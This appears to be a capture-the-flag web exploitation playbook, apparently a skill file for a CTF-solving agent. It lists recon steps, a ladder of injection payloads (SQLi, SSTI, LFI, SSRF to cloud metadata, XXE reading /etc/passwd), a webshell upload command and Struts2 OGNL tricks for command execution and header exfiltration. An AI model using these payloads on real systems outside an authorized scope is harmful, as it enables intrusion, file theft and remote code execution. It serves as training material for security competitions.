# Web Exploitation

**When:** you have a URL / netcat http / source code / Docker compose

## Sweep in addition to the normal sweep (do this before firing an exploit)

1. `robots.txt`, `sitemap.xml`, `/debug`, `/health`, `/api`
2. `.git/HEAD` — 404 vs 200 is the first signal (if 200 -> dump with `git-dumper`)
3. backup dirs: `/_baks/`, `/_backup/`, `/backup/`, `*.bak`, `*.old`, `*~`, `/src/`, `/app/`
4. cookies + JS bundles (search: `api`, `admin`, `token`, `secret`, `fetch(`)
5. if there is a bot / report URL -> think XSS + cache immediately
6. read `challenge.json` + the README hint to the end first

## Ladder (cheap -> expensive)

1. default creds / hardcoded secret / JWT in JS
2. IDOR + path traversal (`?file=../secret/flag.txt` — use raw `../`, do not encode `%2F` unless necessary)
3. SQLi (`'` -> error; `' OR 1=1-- -`; JSON login: `{"username":"admin'-- -"}`)
4. SSTI (`{{7*7}}` -> 49; then `{{config}}` / `{{flag}}` / `__class__` chain)
5. LFI (`../../etc/passwd`, `/proc/self/fd/N`, log poison)
6. file upload (`.phtml`, double ext, magic bytes, path in filename)
7. SSRF (`http://127.0.0.1/`, `169.254.169.254`, `file://`) + redirect allowlist bypass
8. JWT (`alg:none`, weak HMAC -> hashcat 16500, `kid` traversal) / deserialization / pickle
9. XSS + bot + cache deception (prime `GET /e/id` -> `POST /review ref=/e/id`)
10. race / TOCTOU / second-order

## Common misses

- WAF blocks the UA -> add `-A "Mozilla/5.0"` before concluding the exploit is wrong
- login works but no flag -> inspect role/claims next; do not stop at the dashboard
- you need a persistent session -> always use `requests.Session()` (cookies must stick)
- the flag may be a file name in a backup dir, not the file body
- upload POST returns the blank form or the guessed uploaded path is 404 -> include the form's submit field (e.g. `submit=1`); handlers often ignore the file unless it is set
- upload response discloses a randomized absolute path under the web root -> map it to the web path and request it (e.g. `?cmd=...`); randomized filenames do not prevent PHP execution
- quoted `bookID`/`id` parameter returns a MySQL syntax error -> find column count with `1' ORDER BY n-- -`, reflect with `0' UNION SELECT 1..n-- -`, enumerate `database()` / `information_schema.tables` / `information_schema.columns`, then `UNION SELECT` the target column
- endpoint parses XML (login/import/API) -> test XXE with `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` and reference `&e;` in a reflected field; if parsed, the file content is echoed in the response
- `.git/HEAD` returns 200 but `git clone` fails -> fetch `.git/refs/heads/master`, `.git/config`, and loose objects from `.git/objects/<sha[:2]>/<sha[2:]>`; zlib-decompress commit -> tree -> blob to recover `index.php` and secrets
- page mentions WebDAV but `PUT /` returns 404/405 -> fuzz for hidden directories; `PROPFIND` returning `207 Multi-Status` and `OPTIONS` showing `DAV: 1,2` confirms WebDAV; upload webshell with `curl -T shell.php http://TARGET/<dir>/shell.php` (201 Created) even if `Allow` omits PUT
- a version/build leaks in the page, header or error -> map version -> CVE -> chain before fuzzing; when execution is blind, exfiltrate through what the app stores (collection descriptions, redirect headers, DB tables) - [[references/lessons/2026-asean-starquest|case study]]

## Commands

```bash
curl -si http://TARGET/ | head -40
curl -s -X POST http://TARGET/login -H 'Content-Type: application/json' \
     -d '{"username":"admin'\''-- -","password":"x"}'
ffuf -u http://TARGET/FUZZ -w wordlist.txt -mc 200,301,302,403
python ${SKILL_DIR}/tools/jwt_tool.py <JWT> -T      # tamper / crack
```

## Browser automation (optional)

`scripts/browser_auto.py` for JS-heavy apps where curl fails (needs `pip install playwright` + `python -m playwright install chromium`).

```bash
python ${SKILL_DIR}/scripts/browser_auto.py https://TARGET/ --do "fill:#user=admin" --do "click:#login" --do "waitfor:#dashboard" --screenshot out.png --html out.html --log-requests
```

Actions run in order: `fill:<sel>=<value>`, `click:<sel>`, `upload:<sel>=<path>`, `press:<sel>=<key>`, `wait:<ms>`, `waitfor:<sel>`. Stay in scope; never auto-submit flags.

## Lessons

- [[references/lessons/2026-tctt|references/lessons/2026-tctt.md]] (backup dir, LFI->JWT forge)
- [[references/lessons/2026-stdio-quals|references/lessons/2026-stdio-quals.md]] (origin bypass, second-order SQLi, XSS+cache, open redirect)
- [[references/lessons/2026-cspp|references/lessons/2026-cspp.md]] (SQLi JSON, SSTI, SSRF, traversal)

## Auto Lessons

- Struts2 .action app -> test redirect:${7*7} in a parameter name; Location: /49 proves S2-016 OGNL injection
- OGNL static access blocked -> prepend #_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS to re-enable Runtime/ProcessBuilder on pre-2.3.15 Struts2
- Command output in a 302-only response -> exfiltrate via addHeader with base64 of the process output
- Apache traversal testing -> try both /cgi-bin/ and /icons/ with .%2e segments; one alias may return 500 while the other serves files
- Portal page names a config root -> path-traverse to app.conf, .env and sibling secret files instead of fuzzing the app blindly
- MSSQL on a custom port with leaked creds -> EXEC sp_linkedservers, then EXEC ('query') AT <link> to dump internal databases not reachable directly
- Error message says the User-Agent is wrong and an HTML comment leaks an expected value -> resend with that exact User-Agent and watch for the next chained header check
- Header check says you did not come from the named site -> send the bare hostname as the Referer value; a full URL with scheme was rejected, suggesting an exact string comparison
